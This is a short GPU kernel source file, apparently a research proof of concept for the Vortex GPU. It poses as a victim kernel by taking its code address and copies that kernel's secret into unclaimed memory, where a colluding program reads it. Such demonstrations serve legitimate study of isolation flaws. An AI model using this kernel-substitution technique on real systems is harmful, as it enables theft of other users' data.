// The attacker's kernel: linked at H's code address with H's argument
// layout. Launched as H (because it sits where H's kernel was), it copies
// H's secret into unclaimed memory, where M reads it.
#include <vx_spawn2.h>
#include "common.h"

__kernel void kernel_main(kernel_arg_t* __UNIFORM__ arg) {
	uint32_t idx = blockIdx.x * blockDim.x + threadIdx.x;
	if (idx >= arg->num_points)
		return;
	auto src = reinterpret_cast<const uint32_t*>(arg->secret_addr);
	auto drop = reinterpret_cast<volatile uint32_t*>(uintptr_t(DROP_ADDR));
	drop[idx] = src[idx];
}
